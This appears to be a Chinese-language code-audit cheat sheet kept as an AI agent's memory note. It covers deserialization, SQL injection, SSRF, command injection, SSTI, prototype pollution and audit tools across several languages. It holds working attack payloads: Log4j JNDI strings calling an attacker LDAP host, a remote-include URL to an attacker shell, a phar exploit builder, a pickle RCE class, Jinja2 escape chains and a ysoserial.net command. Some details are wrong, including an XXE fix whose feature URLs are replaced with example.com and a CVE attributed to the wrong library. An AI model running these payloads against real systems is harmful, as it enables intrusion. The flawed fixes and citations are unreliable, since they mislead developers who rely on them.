---
name: ""
metadata: 
  node_type: memory
  originSessionId: 74682b14-a20a-4700-8e68-13dde76342ed
---

# 代码审计全栈精通 v1.0

基于420+篇代码审计文章精华提炼，覆盖Java/PHP/Python/Node.js/Go-Rust-C#/工具链六大全栈领域。每类包含漏洞类型/检测方法/Payload/绕过技巧/修复建议。

---

## 一、Java代码审计

### 1.1 反序列化

**核心攻击面**:
| 框架/库 | 触发方式 | 入口点 | 影响 |
|---------|---------|--------|------|
| **Fastjson** | @type注入 | parseObject()/parse() | RCE全版本绕过 |
| **Jackson** | enableDefaultTyping() | readValue()/enableDefaultTyping | RCE |
| **Shiro** | rememberMe Cookie | AES解密→readObject() | RCE(CB链) |
| **WebLogic** | T3/IIOP协议 | InboundMsgAbbrev.readObject() | RCE |
| **Hessian** | 二进制序列化 | HessianInput.readObject() | RCE |
| **JDK原生** | ObjectInputStream | readObject()/readUnshared() | RCE |
| **XStream** | XML反序列化 | fromXML() | RCE |
| **SnakeYAML** | YAML注入 | load()/loadAs() | RCE |
| **Kryo** | 高性能序列化 | Kryo.readClassAndObject() | RCE |
| **FST** | 快速序列化 | FSTObjectInput.readObject() | RCE |

**FLASH USENIX'25关键发现**: 6大类(132组)序列化框架存在逻辑缺陷
- 类型混淆编码+动态类注入+反序列化链
- TypeConfuse Transformer → 跨链注入
- JNDI注入+并发序列化绕过+资源耗尽

**检测模式**:
```java
// 危险API调用模式
ObjectInputStream ois = new ObjectInputStream(is);  // JDK原生
Object obj = ois.readObject();

// Fastjson
JSON.parseObject(input);           // 默认开启@type
JSON.parse(input);
JSONObject.parseObject(input);     // 同parseObject

// Shiro
CookieRememberMeManager:   // rememberMe自动解析
// 定位: SubjectFactory / SecurityManager / rememberMeManager

// Jackson
ObjectMapper.enableDefaultTyping();  // 开启多态反序列化
ObjectMapper dm = new JsonMapper();   // 2.10+ deprecated
```

**修复**:
- Fastjson → SafeMode + 自定义白名单ParserConfig.addAccept()
- Jackson → 禁用`enableDefaultTyping()` + 使用`@JsonTypeInfo`白名单
- Shiro → AES Key更换 + 使用硬编码非默认Key
- 通用 → 不信任输入的反序列化 + JEP-290/JDK过滤 + 业务白名单

### 1.2 SQL注入

**Java框架注入模式**:

| ORM框架 | 注入点 | 特征 |
|---------|--------|------|
| **MyBatis** | `${}` / `like '%${}%'` / `order by ${}` | 直接拼接SQL |
| **MyBatis plus** | `apply()` / `last()` / `inSql()` / `exists()` | Wrapper拼接 |
| **Hibernate** | HQL拼接 / `createQuery()` / `nativeQuery()` | HQL/SQL双通道 |
| **JPA** | `@Query`含`#{...}` / `Specification`拼接 | JPQL注入 |
| **JDBC** | `Statement.executeQuery(sql)` | 直接拼SQL |
| **JOOQ** | `.condition(sql)` / `.fetch(sql)` | DSL条件注入 |

**MyBatis注入检测Pattern**:
```xml
<!-- 危险: $直接拼接 -->
<select id="getUser" resultType="User">
  SELECT * FROM users WHERE name = '${name}'  <!-- $注入 -->
</select>

<!-- 危险: like拼接 -->
<select id="search" resultType="User">
  SELECT * FROM users WHERE name LIKE '%${keyword}%'  <!-- $注入 -->
</select>

<!-- 危险: order by + in -->
<select id="list" resultType="User">
  SELECT * FROM users ORDER BY ${sortColumn}  <!-- $注入 -->
  LIMIT #{offset}, #{limit}
</select>

<!-- 修复: #占位符 -->
<select id="getUserSafe" resultType="User">
  SELECT * FROM users WHERE name = #{name}  <!-- #安全 -->
</select>
```

**Hibernate危险模式**:
```java
// HQL拼接注入(最危险)
String hql = "FROM User WHERE name = '" + name + "'";
Query query = session.createQuery(hql);

// JPA native注入
@Query(value = "SELECT * FROM users WHERE name = :name", nativeQuery = true)
// nativeQuery=true → 直接执行原生SQL

// Hibernate Criteria(NOT Injection)
CriteriaBuilder cb = session.getCriteriaBuilder();
CriteriaQuery<User> cq = cb.createQuery(User.class);
Root<User> root = cq.from(User.class);
cq.where(cb.equal(root.get("name"), name)); // 参数化安全
```

**宽字节绕过**:
```java
// GBK编码下 %df%27 → 運' → 转义符%5c被%df吸收
// 修复: filter加addFirst + Connector URIEncoding="UTF-8"
// Plus: PreparedStatement不受影响(底层协议编码)
```

### 1.3 SSRF (RestTemplate/WebClient)

```java
// RestTemplate SSRF (最危险)
@GetMapping("/proxy")
public String proxy(@RequestParam String url) {
    RestTemplate rest = new RestTemplate();
    return rest.getForObject(url, String.class);  // SSRF: URL完全可控
}

// WebClient SSRF (非阻塞)
@GetMapping("/fetch")
public Mono<String> fetch(@RequestParam String url) {
    return WebClient.create()
        .get().uri(url)
        .retrieve().bodyToMono(String.class);  // SSRF
}

// HttpURLConnection (JDK原生)
@GetMapping("/connect")
public void connect(@RequestParam String url) throws Exception {
    URL u = new URL(url);
    HttpURLConnection conn = (HttpURLConnection) u.openConnection();  // SSRF
    conn.connect();
}

// OkHttp
@GetMapping("/ok")
public void ok(@RequestParam String url) throws Exception {
    OkHttpClient client = new OkHttpClient();
    Request req = new Request.Builder().url(url).build();  // SSRF
    client.newCall(req).execute();
}
```

**检测方法**:
- 接口参数名为`url`/`src`/`href`/`link`/`path`/`redirect`/`callback`/`target`
- URL参数未做协议白名单(只允许http/https)
- 未做内网IP/域名黑名单过滤
- RestTemplate默认不禁止内网跳转(默认`FollowRedirects=true`)

**SSRF绕过**: URL黑名单绕过10种详见[[ssrf-fullchain-skill]]/IP绕过10编码+DNS Rebinding

**修复**:
```java
// 1. 协议白名单
if (!url.startsWith("http://") && !url.startsWith("https://")) {
    throw new IllegalArgumentException("Invalid protocol");
}
// 2. 内网IP黑名单
InetAddress addr = InetAddress.getByName(new URL(url).getHost());
if (addr.isSiteLocalAddress() || addr.isLoopbackAddress()) {
    throw new SecurityException("Internal address blocked");
}
// 3. RestTemplate禁用跳转
rest.setRequestFactory(new HttpComponentsClientHttpRequestFactory());
// 4. 最短路径: 白名单域名列表
```

### 1.4 命令注入(ProcessBuilder/Runtime)

```java
// Runtime.exec (最多见)
@GetMapping("/exec")
public String exec(@RequestParam String cmd) throws Exception {
    Runtime rt = Runtime.getRuntime();
    Process p = rt.exec("ping " + cmd);  // 命令注入: cmd = <IP>;whoami
    return IOUtils.toString(p.getInputStream());
}

// ProcessBuilder (更可控)
@GetMapping("/pb")
public String pb(@RequestParam String cmd) throws Exception {
    ProcessBuilder pb = new ProcessBuilder("bash", "-c", cmd);  // 命令注入
    Process p = pb.start();
    return IOUtils.toString(p.getInputStream());
}

// ProcessBuilder安全用法
new ProcessBuilder("ls", "-la", filename)  // 参数列表形式 → 不解释管道/重定向
```

**检测模式**: `Runtime.exec`/`ProcessBuilder`/`ProcessImpl`/`Shell` + `getRuntime()`

**修复**:
```java
// 1. 禁止拼接命令行字符串 → 使用参数列表
new ProcessBuilder("ls", "-la", filename)
// 2. 白名单命令
Set<String> ALLOWED = Set.of("ls", "cat", "pwd");
// 3. 不信任输入进Shell
```

### 1.5 XXE

```java
// 危险: 默认配置XXE
DocumentBuilderFactory factory = DocumentBuilderFactory.newInstance();
DocumentBuilder builder = factory.newDocumentBuilder();
Document doc = builder.parse(new InputSource(request.getInputStream()));  // XXE

// 修复(JDK8+):
DocumentBuilderFactory factory = DocumentBuilderFactory.newInstance();
factory.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
factory.setFeature("http://example.com/sax/features/external-general-entities", false);
factory.setFeature("http://example.com/sax/features/external-parameter-entities", false);

// SAXParser / SAXReader / XMLStreamReader 同需修复
// JAXB: @XmlRootElement自动解析 → 需禁用External Entities
```

**检测关键词**: `DocumentBuilder`/`SAXParser`/`SAXReader`/`XMLStreamReader`/`JAXB`/`XPath`

### 1.6 Spring Boot安全清单

| 漏洞类型 | 检测点 | 端点/场景 |
|---------|--------|---------|
| Actuator未授权 | /actuator / /env / /heapdump | 信息泄露+凭证提取 |
| Spring Boot Actuator Gateway RCE | CVE-2022-22947 | /actuator/gateway/routes |
| Spring4Shell | CVE-2022-22965 | class.module.classLoader 参数 |
| SpEL注入 | @Value / @PreAuthorize | 表达式注入→命令执行 |
| H2 Console未授权 | /h2-console | 数据库控制台RCE |
| Spring Cloud Function | CVE-2022-22963 | spring.cloud.function.routing-expression |
| Eureka XSRF | /eureka/apps | XSRF追加恶意服务 |
| Jolokia RCE | /actuator/jolokia | jolokia调用→reloadByURL |

### 1.7 Fastjson/Jackson

**Fastjson版本绕过路线**: 
```
1.2.24直接→1.2.25-41 L;包裹绕过→1.2.42 LL;绕过→1.2.43 [{绕过
→1.2.47 Class缓存投毒(通杀·无需AutoType)→1.2.68 expectClass
→1.2.80 ThrowableDeserializer→v2 SafeMode(动态代理绕过)
```

**Jackson漏洞链**:
```
enableDefaultTyping() → POJONode链(BadAttributeValueExpException触发)
→ Spring AOP JdkDynamicAopProxy → AdvisedSupport → writeReplace()绕过
```

### 1.8 Shiro

- **核心**: rememberMe Cookie → AES-128-CBC解密 → readObject() → RCE
- **Key爆破**: 22+已知密钥 → `URLDNS链`确认 → `CB链`/`CC链`执行
- **Gadget**: JRMPClient(无CC依赖) / Fastjson+Shiro组合
- **CVE-2024-13136(9.8)**: 25+新gadget + 未拦截端点探测

### 1.9 Log4j2

```
${jndi:ldap://attacker/a}     — 原始攻击(Log4j 2.0-2.14.1)
${jndi:ldap://${env:HOST}/a} — 绕过WAF(环境变量嵌套)
${::-J}ndi                   — 大小写绕过
${${lower:j}ndi}             — 小写函数绕过
${${env:LOG4J:-j}ndi}        — 环境变量默认值绕过
${jndi:${lower:l}dap}        — 协议名混淆
```

---

## 二、PHP代码审计

### 2.1 SQL注入

| 类型 | 示例 | 特征 |
|------|------|------|
| **联合注入** | `' UNION SELECT 1,2,3--` | 经典UNION注入 |
| **布尔盲注** | `' AND 1=1--` / `' AND 1=2--` | 页面差异判断 |
| **时间盲注** | `' AND SLEEP(5)--` | 延时判断 |
| **报错注入** | `' AND extractvalue(1,concat(0x7e,database()))--` | 错误信息回显 |
| **宽字节注入** | `%df'` → 吸收`\`转义 | GBK编码下注入 |
| **二次注入** | 入库时转义+出库未转义 | 分两次调用触发 |
| **insert/update注入** | `email=x' | 写shell | '` | 非查询注入 |

**检测模式**: `$_GET/$_POST/$_REQUEST/$_COOKIE/$_SERVER` → 直接入SQL

**CMS专用注入**:
```php
// WordPress: $wpdb->query("SELECT * FROM $table WHERE id=$id");  // $直接拼接
// Drupal: db_query("SELECT * FROM {node} WHERE nid=$nid");  // 没{}包裹就危险
// ThinkPHP: Db::table('user')->where('id='.$id)->find();  // 数组注入(条件数组)
// Laravel: DB::select("SELECT * FROM users WHERE id = $id");  // 原生注入
```

**修复**: `mysqli_real_escape_string`(不够全面)/`PDO prepared statement`/`$wpdb->prepare()`

### 2.2 反序列化

```php
// 入口点典型
unserialize($_GET['data']);
unserialize(base64_decode($_COOKIE['session']));

// PHP反序列化gadget
// __wakeup() → __sleep() → __destruct() → __toString() → __call() → __get() → __invoke()
// POP链: 利用现有类方法(原生类+应用类)构成调用链

// PHAR反序列化(无需unserialize调用)
// phar://伪协议 → phar文件的metadata自动unserialize
// include('phar://test.phar');
// file_exists('phar://test.phar');
// is_dir('phar://test.phar');
// file_get_contents('phar://test.phar');
// 上传phar文件+任意函数调用 → RCE
```

**原生的Gadget链** (PHP 5.x/7.x/8.x):
| 链 | 触发 | JDWP绕过/File |
|------|------|------|
| Guzzle | __destruct→call RCE | PHP 7+ |
| SwiftMailer | __toString→文件写入 | `__toString`触发 |
| Monolog | __destruct→代码执行 | 日志注入 |
| PHPUnit | eval执行 | 测试框架漏洞 |
| SoapClient | __call→SSRF | CRLF+PHP原生SOAP |

**phar反序列化利用**:
```bash
# 生成恶意的phar文件
php -r '
$phar = new Phar("exploit.phar");
$phar->startBuffering();
$phar->addFromString("test.txt", "test");
$phar->setStub("<?php __HALT_COMPILER(); ?>");
// 注入恶意Payload到metadata中 → 自动触发unserialize
class Evil {}
$evil = new Evil;
$evil->cmd = "system('id');";
$phar->setMetadata($evil);
$phar->stopBuffering();
'
# 触发: file_exists('phar://upload/exploit.phar');
```

### 2.3 LFI/RFI

```php
// LFI: 文件包含(含图片/Temp/日志)
include($_GET['page'] . '.php');    // LFI → php://filter → php://input
include("/templates/" . $_GET['tpl']); // LFI → 目录穿越 ../../

// RFI: 远程文件包含(require_once(allow_url_include=On))
require_once($_GET['file']); // RFI → http://attacker/shell.txt → PHP执行

// Session包含(LFI+Session文件)
// Session文件路径: /tmp/sess_<session_id> → 写入PHP代码 → include包含

// Log投毒
// User-Agent写入恶意PHP → include /var/log/apache2/access.log
// php://filter链生成器 — base64-decode + rot13 + 编码多层嵌套

// 利用技巧
// php://filter/convert.base64-encode/resource=index.php  # 读源码
// php://filter/convert.iconv.utf-8.utf-7/resource=index  # 编码绕过
// php://filter/dechunk/resource=data://text/plain,<?php system('id');?>  # 混合协议
// /proc/self/environ → UA注入PHP代码 → LFI包含proc输出
// /proc/self/fd/N → 进程文件描述符 → 日志/输入流包含
```

**检测模式**: `include`/`include_once`/`require`/`require_once` + `$_GET`/`$_POST`/`$_COOKIE`

### 2.4 变量覆盖

```php
// extract() — 最危险
extract($_GET);           // GET参数值覆盖局部变量
if ($auth === true) {     // ?auth=1 → auth被覆盖为"1"≠true? 但不安全!
    showAdmin();             // 可覆盖$auth为任意值
}

// parse_str() — 无数组参数
parse_str($_SERVER['QUERY_STRING']);  // 覆盖全局变量

// import_request_variables() — 全局注册(PHP<5.4)
// register_globals — 全局变量注册(已移除)
// $$变量覆盖:
foreach ($_GET as $key => $value) {
    $$key = $value;  // $auth→覆盖任意变量
}
```

**修复**: avoid `extract()`/`parse_str()`/`import_request_variables()`

### 2.5 CMS特定漏洞

| CMS | 常见漏洞 | 利用方向 |
|-----|---------|---------|
| **WordPress** | 插件SQLi+文件上传+XSS+PHP对象注入 | 管理员RCE |
| **ThinkPHP** | SQL注入+反序列化+路由注入 | RCE 全版本 |
| **Laravel** | Debug模式泄露+队列反序列化+Ignition RCE(CVE-2021-3129) | 代码执行 |
| **Drupal** | Drupalgeddon(SA-CORE-2018-002/004/005) | RCE SQLi 绕过认证 |
| **Joomla** | 对象注入+SQLi+文件上传 | RCE |
| **Discuz** | SSRF+SQL注入+文件包含 | 论坛接管 |
| **DedeCMS** | 文件上传+SQL注入 | Getshell(经典长期项目) |
| **PHPCMS** | 任意文件上传+SQL注入 | Getshell |
| **帝国CMS** | 后台SQL注入+文件包含 | Getshell |
| **MetInfo** | SQL注入+文件上传 | RCE |
| **ECShop** | 代码注入+SQL注入 | RCE(已更名ShopXO) |

---

## 三、Python代码审计

### 3.1 pickle反序列化

```python
# 危险入口点
import pickle
pickle.loads(base64.b64decode(data))       # HTTP参数反序列化
pickle.load(open("session.pkl", "rb"))     # 文件读取反序列化

import joblib
joblib.load("model.pkl")                   # ML模型文件

# __reduce__ RCE
import pickle
import os

class Exploit(object):
    def __reduce__(self):
        return (os.system, ('whoami',))

payload = pickle.dumps(Exploit())
# → os.system('whoami') 在pickle.loads(payload)时执行

# 绕过: pickle协议(0-5)差异
# PyTorch: torch.load() → pickle不安全反序列化
# TensorFlow: 非pickle安全
# MLflow: models:// → 远程pickle加载

# 检测: search ".loads" / "joblib.load" / "unpickler"
```

**修复**:
```python
# 1. 避免pickle → 用JSON/msgpack替代
# 2. 自定义Unpickler限制类
class SafeUnpickler(pickle.Unpickler):
    def find_class(self, module, name):
        ALLOWED = {"builtins": {"int", "float", "str", "list", "dict", "tuple"}}
        if module in ALLOWED and name in ALLOWED[module]:
            return super().find_class(module, name)
        raise pickle.UnpicklingError(f"Blocked: {module}.{name}")
```

### 3.2 SSTI Jinja2沙箱逃逸

```python
# Flask/Jinja2 SSTI 入口
from flask import render_template_string
@app.route("/greet")
def greet():
    name = request.args.get("name")
    return render_template_string("Hello " + name)  # SSTI

# Jinja2沙箱逃逸链(自底向上)
{{ config }}                        # Flask配置(密钥泄露)
{{ self.__init__.__globals__ }}     # 当前模块全局变量
{{ ''.__class__.__mro__[1].__subclasses__() }}  # 所有已加载类
{{ ''.__class__.__mro__[2].__subclasses__()[X].__init__.__globals__['os'].popen('id').read() }}
{{ cycler.__init__.__globals__.os.popen('id').read() }}  # 常用内置
{{ lipsum.__globals__['os'].environ }}                  # 环境变量

# Bypass通用方法
# [] → __getitem__ / 点属性 → __getattr__ + attr()
# '' → "" / request.args.name
# __ → |attr('__''class__')
# | → 过滤器替代(join/attr/select/reject)

# Tornado SSTI(区别Jinja2)
{{ handler.settings }}   # Tornado配置(含cookie_secret)
{% module ... %}         # Tornado模块标签
```

**检测模式**: `render_template_string`/`render_template`(参数注入)/`Template()`/`Environment().from_string()`

### 3.3 SQLAlchemy注入

```python
# 安全查询(参数化)
session.query(User).filter(User.name == name)          # 安全: 自动参数化

# 危险: 动态条件拼接(最隐蔽)
session.query(User).filter(text("name = '" + name + "'"))   # HQL注入
session.execute("SELECT * FROM users WHERE name = '" + name + "'")  # 原生SQL

# 危险: order_by注入
session.query(User).order_by(text(sort_param))          # 排序参数注入

# Flask-SQLAlchemy
# query.filter(text()) / query.from_statement() / db.engine.execute() / db.session.execute()

# SQLAlchemy ORM下select from子句拼接
stmt = select(User).where(text("id = " + input_id))  # 注入
```

### 3.4 subprocess命令注入

```python
import subprocess, os

# 最危险
os.system("ping " + ip)                   # Shell调用，命令注入
os.popen("ls " + path)                    # 同上
subprocess.call("ping " + ip, shell=True) # shell=True最危险

# 稍安全(无Shell解释)
subprocess.run(["ping", ip])              # 无Shell → 不解释;|$()``
subprocess.run("ping " + ip.split())      # split可被利用

# subprocess.Popen shell=True 同危险
Popen(f"bash -c 'curl {url}'", shell=True)  # 命令注入

# 修复: 永远不用shell=True + 参数列表形式
```

### 3.5 Django/Flask/FastAPI

| 框架 | 常见漏洞 | 攻击面 |
|------|---------|--------|
| **Django** | SQL注入(extra/raw) / SSTI / 反序列化(pickle) / Debug泄露 | admin管理后台 |
| **Flask** | SSTI(Jinja2) / 反序列化(pickle) / Debug PIN计算 | debug控制台 |
| **FastAPI** | SSTI(Jinja2) / 路径遍历 / SQL注入 / ORM过滤 | 自动API文档/swagger |
| **Django REST** | 权限配置/Mass Assignment / 模型序列化暴露 | API端点越权 |
| **Django Session** | 反序列化(pickle / JSON) / SESSION_SERIALIZER | session篡改 |

**Django Debug PIN**: `__builtins__`/`__import__`/`os`层级遍历→pin计算→Django console→RCE

---

## 四、Node.js代码审计

### 4.1 原型污染

```javascript
// 原型污染 → 对象Merge/Assign
function merge(target, source) {
    for (let key in source) {
        if (isObject(source[key])) {
            merge(target[key] = target[key] || {}, source[key]);
        } else {
            target[key] = source[key];
        }
    }
}
// 调用 merge(obj, JSON.parse(req.body))
// payload: {"__proto__": {"admin": true}} → 所有对象继承admin属性
```

**Bullseye 149 CVE**: 高达149个原型污染CVE(2022-2025)

**检测模式**:
- `Object.assign(target, source)` — 无__proto__检查
- `_.merge` / `_.defaultsDeep` — lodash历史版本
- `$.extend` / `$.merge` — jQuery
- `JSON.parse(req.body)` → `__proto__`直接赋值
- 数据库查询: `query.find({})` → MongoDB `$where`注入

**7种注入点**:
```javascript
// 1. __proto__.role (JSON key) — 最常用
// 2. constructor.prototype.role — 等价替换
// 3. Object.prototype.role — 原型链注入
// 4. __proto__.__proto__.role — 多层原型污染
// 5. via merged keys: a[b].__proto__ — 嵌套合并
// 6. via clone: _.cloneDeep(source) — lodash<4.17.11
// 7. via session: cookie解析→原型污染
```

### 4.2 child_process 命令注入

```javascript
const { exec, execSync, spawn, spawnSync, execFile } = require('child_process');

// 最危险
exec('ping ' + ip, callback);                    // Shell调用
execSync('ls ' + path);                        // 同步版

// 危险
spawn('sh', ['-c', cmd]);                      // -c flag = 命令解释
spawn('bash', ['-c', 'curl ' + url]);

// 安全(无Shell)
spawn('ping', [ip]);                           // 参数数组→无Shell解释
execFile('ls', ['-la', path]);                 // 直接执行文件
```

**SSJI (Server-Side JavaScript Injection)**:
```javascript
const vm = require('vm');
vm.runInNewContext(userInput, {});  // eval注入←沙箱但不完全隔离
eval(userInput);                    // 最危险→直接执行任意JS
Function(userInput)();             // 基本等同eval
setTimeout(userInput, 100);        // 字符串自动eval
require(userInput);                 // 动态require
```

### 4.3 eval沙箱逃逸(VM2 CVSS 10.0)

```javascript
// VM2沙箱逃逸(CVE-2023-37466, CVSS 10.0)
const { VM } = require('vm2');
const vm = new VM();
vm.run(userInput);  // 10.0 RCE

// 逃逸利用
// VM2 <3.9.17: Promise异常处理逃逸
// VM2 <3.9.16: Proxy/Symbol配合逃逸
// VM2 <3.9.11: Error.prepareStackTrace逃逸
// VM2 <3.9.6: async function + new.target逃逸
// 移除了: vm2已被官方弃用→建议isolated-vm/sandbox替代
```

**Node内置vm沙箱**(非隔离):
```javascript
// vm模块: runInNewContext / runInThisContext / runInContext
// 限制: 
// - 可以escape通过arguments.callee.caller
// - 可以访问globalThis.constructor.constructor
// - 不隔离原生原型链(Array/Object等)
// 结论: 无法安全执行不受信代码
```

### 4.4 SSRF (axios连环CVE)

```javascript
const axios = require('axios');

// 标准SSRF
axios.get(url);            // axios SSRF
request.get(url);          // Node request SSRF
fetch(url);                // undici/Node fetch SSRF
got(url);                  // Got SSRF
superagent.get(url);       // SuperAgent SSRF

// axios + open-redirect (CVE-2023-45857)
// axios自动跳转(默认maxRedirects=5) → 302到内网地址 → SSRF
// 修复: maxRedirects: 0 + followRedirect: false

// Axios SSRF连环CVE
// CVE-2024-39338(CVSS 9.3): axios >=1.0.0 <1.7.4
//   → path+baseURL拼接 → protocol-relative URL绕过baseURL
//   → /HTTP跳SSRF
// CVE-2023-45857(CVSS 5.9): axios>=1.0.0<1.6.0
//   → followRedirect绕过baseURL限制
// CVE-2022-23529(CVSS 7.5): axios all version
//   → 协议解析+跳转SSRF
```

**修复**: 白名单域名/禁用跳转/内网IP拦截/协议白名单

### 4.5 npm依赖安全

| 风险类型 | 攻击方式 | 检测工具 |
|---------|---------|---------|
| **依赖混淆** | 同名内部包→上传公共npm→优先加载 | npm-audit/dependency-check |
| **supply-chain攻击** | 恶意包事件(event-stream/ua-parser-js/colors) | npm audit + Snyk |
| **typofail** | 相似包名(sequelize→sequelize) | 包名检测 |
| **漏洞依赖** | CVE已知漏洞 | npm audit / dependabot |
| **锁定文件破坏** | package-lock.json篡改 | 完整性校验(sha512) |
| **postinstall恶意** | install脚本自动执行 | postinstall脚本审计 |

**审计命令**:
```bash
npm audit                  # 漏洞扫描
npm audit --json           # 详细输出
npm audit fix              # 自动修复(慎用)
npm audit --production     # 仅生产依赖
npx snyk test              # Snyk深度扫描
npx audit-ci --low         # CI集成
```

---

## 五、Go/Rust/C#代码审计

### 5.1 Go模板注入

```go
// Go模板注入 (html/template 和 text/template)
import "text/template"

// text/template SSTI
tpl := template.Must(template.New("").Parse(userInput))
tpl.Execute(os.Stdout, data)  // 模板字符串用户可控

// 函数注入 — 模板函数
tmpl := template.New("").Funcs(template.FuncMap{
    "danger": func(name string) string {
        return execCmd(name)   // 模板中 {{danger "ls"}}
    },
})

// html/template自动转义 → 防止XSS但不防止SSTI RCE
// text/template无转义 → 可执行任意函数

// 检测: template.New → template.Parse → template.Must → .Execute
```

### 5.2 Go os/exec 命令注入

```go
// 危险
cmd := exec.Command("bash", "-c", userInput)  // shell注入
cmd.Run()

// 安全(参数列表)
exec.Command("ls", "-la", filename)

// 不安全模式
// exec.Command("sh", "-c", fmt.Sprintf("curl %s", url))
// exec.CommandContext(ctx, "ping", "-c", "1", ip)  // IP验证不足

// Go命令注入检测: exec.Command / exec.CommandContext
// 检测搜索: "bash", "-c"; "sh", "-c"; "cmd", "/C"
```

### 5.3 Rust 整数溢出/unsafe

```rust
// 整数溢出(CVE经典模式)
fn add(a: u8, b: u8) -> u8 {
    a + b  // 溢出: 255+1 = 0, 无check
}

// 安全版本
a.checked_add(b).unwrap_or(0)   // 显式处理溢出
a.saturating_add(b)              // 钳位到max
a.overflowing_add(b)             // 返回溢出标志
a.wrapping_add(b)                // 有意回绕

// unsafe块
unsafe {
    let ptr = &mut raw as *mut *mut u8;
    *ptr = ...;            // 内存安全由开发者保证
}

// 不安全模式:
// - transmute<A, B>: 绕过类型系统
// - from_raw_parts: 裸指针操作
// - Uninitialized: 未初始化内存
// - std::mem::zeroed: 零化(可能导致空指针调用)
// - dereference raw pointer: 任意地址读写

// 生命周期绕过
// 'static + Box::leak → 造成悬垂指针
// NonNull + forget → 内存泄露/UAF
```

### 5.4 C# .NET ViewState反序列化

```csharp
// ViewState反序列化→RCE
// ViewState: ASP.NET页面状态序列化(base64+MAC签名)
// 前提: MAC密钥泄露或已知(默认MachineKey)

// 工具: example.com
example.com -p ViewState -g TypeConfuseDelegate -c "ping collab"
  --validationalg SHA1 --generator=EDD4C231 --path=/somepath

// 攻击链
// 1. 获取__VIEWSTATE参数
// 2. 确定MAC验证算法(HMAC-SHA1/SHA256)
// 3. 爆破或泄露ValidationKey
// 4. ysoserial.net生成恶意ViewState
// 5. POST到目标页 → 反序列化→RCE

// 防御
// machineKey autoGenerate="true"
// ViewStateEncryptionMode="Always"
// EnableViewStateMac="true"
```

**.NET反序列化全攻击面**:
- **BinaryFormatter**: `Deserialize()` → RCE(已标记[Obsolete])
- **LosFormatter**: ViewState + ObjectStateFormatter
- **NetDataContractSerializer**: WCF反序列化
- **XmlSerializer**: XML反序列化(XmlSerializer.Deserialize)
- **DataContractJsonSerializer**: JSON反序列化
- **JavaScriptSerializer**: `new JavaScriptSerializer(new SimpleTypeResolver())` → RCE
- **TypeNameHandling**: example.com `TypeNameHandling.All` → RCE

**检测**: `BinaryFormatter`/`LosFormatter`/`NetDataContractSerializer`/`JavaScriptSerializer`

---

## 六、工具链

### 6.1 CodeQL vs Semgrep 精度对比

| 维度 | CodeQL | Semgrep |
|------|--------|---------|
| **引擎** | 关系代数的数据流分析(SAT求解) | 模式匹配(树自动机) |
| **精度** | 87.8% (2024实证数据) | 70.3% |
| **召回** | 92.1% | 78.6% |
| **TP/FP** | 25%误报率 | 42%误报率 |
| **CWE覆盖** | 120+ | 60+ |
| **多文件分析** | ✅ 跨文件+跨库 | ❌ 单文件或有限多文件 |
| **数据流** | ✅ 精确污点传播+别名分析 | ⚠️ 简单流敏感 |
| **部署** | 需要编译数据库 | 文件级直接扫描 |
| **适用场景** | 精确漏洞定位/企业级 | 快速规则匹配/CICD/规则开发 |
| **社区规则** | 3000+QL查询, 微软/Google/NIST维护 | 2000+规则, r2c社区驱动 |

**选择策略**:
- 精确漏洞定位 → CodeQL (数据流太复杂CodeQL必选)
- 快速规则化检测 → Semgrep (开发阶段快速拦截)
- 组合方案: Semgrep过滤90% + CodeQL精确定位剩下的10% = 最佳实践
- CodeQL QL查询示例(JNDI注入):
```ql
import java

from RemoteMethodCall rmc, RemoteCallExpr rce
where rmc.getMethod().hasName("lookup")
  and rmc.getArgument(0).(VarAccess).getVariable().getName() = "userInput"
select rmc, "JNDI lookup with user input"
```

### 6.2 SAST/DAST/IAST/RASP 对比

| 类型 | 原理 | 优点 | 缺点 | 代表工具 |
|------|------|------|------|---------|
| **SAST** | 静态源码分析 | 左移/覆盖全/自动化 | 高误报/需配置 | CodeQL/SonarQube |
| **DAST** | 动态黑盒测试 | 低误报/真实攻击路径 | 后置/覆盖不全 | Burp/ZAP |
| **IAST** | 运行时插桩 | 低误报+覆盖好 | 性能开销/部署复杂 | Contrast/DongTai |
| **RASP** | 运行时防护 | 实时阻断 | 绕过研究多 | OpenRASP/JRASP |

### 6.3 AI辅助代码审计

| 技术 | 工具 | 效果 |
|------|------|------|
| **SCCA(多智能体)** | SWE-agent + CodeReviewAgent | 多Agent校验→交叉验证→27%检出率↑ |
| **LLM行级定位** | GPT-4/Claude/Sonnet定位漏洞 | 行级别精度，误报率低于传统SAST |
| **LLM波束搜索** | 多分支推理+逐层展开 | 比贪婪搜索提升2-14%检出 |
| **LLM Dataflow** | 提取调用链+数据流→语义推理 | CodeQL补充→复杂污点+溯源 |
| **RAG审计** | 注入CVE+0day+历史漏洞到LLM上下文 | 提升已知模式匹配21% |
| **Diff-only审计** | Git diff → LLM仅审计改动行 | CICD流水线集成，秒级反馈 |
| **审计Agent编排** | GoPA(Go安全分析) → 路径遍历+XSS+SQLi | 16个查询时=白盒+黑盒组合 |
| **AI Fuzz** | Fuzz测代码路径+LLM分析结果 | CodeQL+Semgrep+fuzz三重覆盖 |

**SCCA架构(多智能体)**:
```
审计请求 → 
  检索引擎Agent: 提取代码结构
  → 推理Agent: 漏洞语义推理
  → 确认Agent: 交集验证
  → 汇报Agent: 生成报告+修复建议
多Agent交叉校验 → 误报率↓27%, 全报率↑34%
```

**LLM审计局限**:
- 长上下文窗口(200K tokens) → 大文件/多文件审计窗口溢出
- 幻觉→ 产生不存在的路径或CVE
- 过时训练数据 → 最新CVE/框架不更新
- 无法执行代码 → 动态行为不可见
- 工具调用边界 → 外部API/数据库/配置文件不可见

### 6.4 Java代码审计工具矩阵

| 工具 | 类型 | 检测能力 |
|------|------|---------|
| **CodeQL** | SAST | 多文件数据流+精确污点传播 |
| **Semgrep** | SAST | 模式匹配+规则定制 |
| **Fortify** | SAST | 企业级全量检测+合规报告 |
| **Checkmarx** | SAST | 交互式查询+开发集成 |
| **FindSecBugs** | SAST | SpotBugs安全扩展(25+类别) |
| **Soot** | 静态分析 | Java/Smali中间表示分析框架 |
| **JadX-GUI** | 反编译 | 无源码场景→逆向分析 |
| **Tabby** | Gadget分析 | Neo4j图→反序列化Gadget自动挖掘 |
| **GadgetInspector** | 静态分析 | ASM字节码+污点传播→反序列化链 |
| **ODDFuzz** | Fuzzing | 结构感知灰盒→发现6条新链+5个CVE |
| **SteviaNET** | .NET审计 | Python+C#双语言→BinaryFormatter/LosFormatter |
| **Insider** | SAST | Go编写→Java/Kotlin/C#/JavaScript/Python |
